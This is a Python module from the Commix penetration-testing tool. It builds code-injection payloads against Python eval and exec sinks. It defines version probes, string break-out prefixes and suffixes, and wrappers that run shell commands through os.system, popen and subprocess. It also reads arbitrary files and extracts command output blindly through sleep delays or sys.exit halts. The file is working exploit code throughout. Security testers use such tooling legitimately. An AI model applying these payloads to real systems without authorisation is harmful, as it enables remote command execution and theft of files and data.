#!/usr/bin/env python
# encoding: UTF-8

"""
This file is part of Commix Project (https://commixproject.com).
Copyright (c) 2014-2027 Anastasios Stasinopoulos (@ancst).

This program is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
(at your option) any later version.

For more see the file 'readme/COPYING' for copying permission.
"""

NAME = "python"

# The same name as it is written out to the user, where the switch's own spelling would read wrong.
LABEL = "Python"

"""
An expression whose value says at once that code was evaluated, and which version evaluated it.

The interpreter's own version banner, which no payload carries and no reflection can produce - the
build and compiler it names are written by the interpreter, so seeing them back is the proof.
"""
PROBE = "__import__(\"sys\").version"

"""
The probe on its own, and wrapped in what would render it where the bare value is not.

An evaluation sink here is reached as an expression, and what the application does with the value
is its own business - so the probe is offered as the value, and as a string where the value alone
would not be rendered.
"""
PROBE_FUNCTIONS = ["" + PROBE + "",
  "str(" + PROBE + ")",
  "repr(" + PROBE + ")"
]

# The same probes broken into the string being evaluated, one boundary per row - each row pairing a
# prefix with the suffix that closes it, the way the boundaries below are paired.
PROBE_PAYLOADS = [
  [x for x in PROBE_FUNCTIONS],
  ["+" + x for x in PROBE_FUNCTIONS],
  ["'+" + x + "+'" for x in PROBE_FUNCTIONS],
  ["\"+" + x + "+\"" for x in PROBE_FUNCTIONS],
  ["')+" + x + "+('" for x in PROBE_FUNCTIONS]
]

PROBE_PAYLOADS = [x for payload in PROBE_PAYLOADS for x in payload]

"""
What the probe's own value looks like coming back, and the complaints that say a payload reached an
evaluated string even where nothing was rendered.

The version is followed by the build and the compiler, both in brackets - a shape the payload does
not contain, so a target that merely echoes the payload back cannot match it.
"""
PROBE_REGEX = r"(\d+\.\d+\.\d+[^\s\]]*)\s*\([^)]*\)\s*\[[^\]]+\]"
WARNINGS = ["File \"<string>\"", "(<string>, line ", "invalid syntax", "Traceback (most recent call last)", "SyntaxError",
            "NameError", "eval() arg", "exec() arg"]

"""
The language's own callables that run a command, widest first as the level rises.

Each is written out whole, the import included: there is no bare name for these the way a language
with them built in would have, and the prefix below only adds the bracket.
"""
EXECUTION_FUNCTIONS_LVL1 = ["__import__(\"os\").system"]
EXECUTION_FUNCTIONS_LVL2 = EXECUTION_FUNCTIONS_LVL1 + ["__import__(\"os\").popen"]
EXECUTION_FUNCTIONS_LVL3 = EXECUTION_FUNCTIONS_LVL2 + ["__import__(\"subprocess\").getoutput",
                                                      "__import__(\"subprocess\").call",
                                                      "eval", "exec"]

# Breaking out of the evaluated string, and closing it again behind the payload.
SEPARATORS_LVL1 = [""]
SEPARATORS_LVL2 = SEPARATORS_LVL1 + ["\n"]
SEPARATORS_LVL3 = SEPARATORS_LVL2 + ["\r\n"]

# The whole value as the expression, concatenation onto a value that is already one, and
# concatenation out of a quoted string the value sits inside.
PREFIXES_LVL1 = ["", "+", "'+", "\"+"]
# Closing a call the value sits inside, and a further argument to one.
PREFIXES_LVL2 = PREFIXES_LVL1 + ["')+", "\")+", "',", "\","]
# Ending the statement outright, where the sink runs statements rather than an expression.
PREFIXES_LVL3 = PREFIXES_LVL2 + ["';", "\";", ";", ")", "']", "\"]", "'}", "\"}"]

SUFFIXES_LVL1 = ["", "+'", "+\""]
# Closing the call again, and commenting out whatever the application appends behind it.
SUFFIXES_LVL2 = SUFFIXES_LVL1 + ["+('", "+(\"", "#"]
SUFFIXES_LVL3 = SUFFIXES_LVL2 + ["'#", "\"#", ")#", "]#", "}#", ",'", ",\""]

# How one of the functions above is reached, as a prefix a payload is wrapped in.
def execution_prefix(function):
  return function + "("

"""
Wrap the shell commands a payload runs in what this language renders them with.

There is no statement here that writes to the response the way another language's print does: what
the application renders is the value of the expression it evaluated, so the commands' output is
concatenated and handed back as that value.
"""
def print_statement(separator, commands, chain=None):
  if separator == "":
    return "+".join(run(command) for command in commands)
  return run((chain or separator).join(commands))

"""
The expressions every payload is built out of, spelled the way this language spells them.

What a technique asks of a sink is the same whichever language is evaluating: run this, tell me how
long the answer is, tell me its Nth byte, wait this long if the answer is yes. Only the spelling
differs - so the techniques ask through the names below, and a language is added by writing them
again rather than by touching a payload.

The strings here are quoted with '"', which leaves the boundaries that break out of a single-quoted
string usable and the ones breaking out of a double-quoted string not - the same trade the language
itself imposes, and the sweep simply finds fewer combinations that work on such a target.
"""

"""
A string literal holding the given text.

Whatever is quoted here can itself contain a quote - an interpreter one-liner passed with
'--interpreter' is full of them, and so is any command the user wrote with one. Left as they are,
the first of them ends the literal and the rest is read as code that does not parse.
"""
def _literal(text):
  text = text.replace("\\", "\\\\").replace("\"", "\\\"")
  return "\"" + text.replace("\r", "\\r").replace("\n", "\\n") + "\""

"""
Run a command and yield its output, read as the bytes the command wrote.

Read as text, the handle this language's shortest reader hands back translates every kind of line
break into the one this platform writes: a command printing 'AB\r\n' was answered with 'AB\n', a
carriage return of the output's own came back as a newline, and a length read off it was one short.
Nothing else in this grammar translates anything, and neither does the shell the other techniques
read their answer off, so the output is read as the bytes it is and decoded once, here.

'-1' rather than the name the module gives that value, which would need the module imported a
second time to say; and the pipe is read rather than the exit status checked, so a command the
target refuses is answered with the nothing it printed, the way every other grammar here answers
one.
"""
def run(cmd):
  return ("__import__(\"subprocess\").Popen(" + _literal(cmd) +
          ",shell=True,stdout=-1).communicate()[0].decode(\"utf-8\",\"replace\")")

# Read a file and yield its contents, as the bytes it holds - opened as text, a carriage return in
# the file comes back as a newline, the same way a command's own output would.
def read_file(path):
  return "open(" + _literal(path) + ",\"rb\").read().decode(\"utf-8\",\"replace\")"

"""
Drop the newlines an output ends with, so a length agrees with what a shell's own substitution
would report.

Whitespace of every kind taken off instead, an output ending in a space or a tab was reported
shorter than it is and came back without the part of it that said so: a command printing 'AB  '
was answered with 'AB', while the techniques reading their answer off a substitution handed back
all four characters. A substitution drops newlines and stops at the first byte that is not one -
a carriage return, among them - so that is what comes off here.
"""
def trim(expr):
  return "(" + expr + ").rstrip(chr(10))"

"""
How many bytes an expression is.

Counted off the bytes rather than off what this language calls its characters: a command printing
three Greek letters is six bytes and was reported as three, so the search asked about half of them
and the other half came back as nothing at all. Every other grammar here counts bytes, and the
ordinals the techniques read are byte ordinals, so the two have to agree on what a position is.
"""
def length(expr):
  return "len((" + expr + ").encode(\"utf-8\"))"

"""
The ordinal of an expression's Nth byte, counting from zero.

Sliced rather than indexed, and given something to fall back on: an index past the end raises here
where another language answers zero, and the search asks about bytes that may not be there.
"""
def ordinal(expr, index):
  return ("ord((" + expr + ").encode(\"utf-8\")[" + str(index) + ":" + str(index + 1) +
          "] or b\"\\0\")")

# An expression's value read as a number, for a command whose output is one.
def to_number(expr):
  return "int((" + expr + ") or 0)"

# Wait for as long as the condition is true, and no time at all when it is false.
def delay(timesec, condition):
  return "__import__(\"time\").sleep(" + str(timesec) + "*(" + condition + "))"

"""
Stop the page where the condition does not hold, so what comes back says which it was.
"""
def halt(condition):
  # Empty string rather than a number: the value is spliced into whatever the target was building,
  # and only a string leaves that expression intact for the page to render as it normally would.
  # Double-quoted like every other literal this grammar writes, and not single-quoted like the rest
  # of the language's own strings would be: a boundary that never truly broke out of a surrounding
  # single-quoted string still parses the two quotes right next to each other as one literal ending
  # and the next beginning, so they vanish from what comes back - reading as a real answer to a
  # question nothing ever executed. A double quote inside a single-quoted string is nothing to it.
  return "(\"\" if (" + condition + ") else __import__(\"sys\").exit())"

"""
Evaluate one expression and then another, within a single expression.

A tuple, whose elements are evaluated left to right, with the second one's value taken - there is
no operator here that both sequences and yields the way another language's concatenation does.
"""
def sequence(first, second):
  return "(" + first + "," + second + ")[1]"

# The shell's comparison operators, as this language spells them.
COMPARISON = {"-le": "<=", "-ge": ">=", "-lt": "<", "-gt": ">", "-eq": "==", "-ne": "!="}

# What ends a statement, where the boundary being tested can carry one.
TERMINATOR = ";"

# A space as one of this language's own strings can also spell it.
ESCAPED_SPACE = "\\x20"

# eof
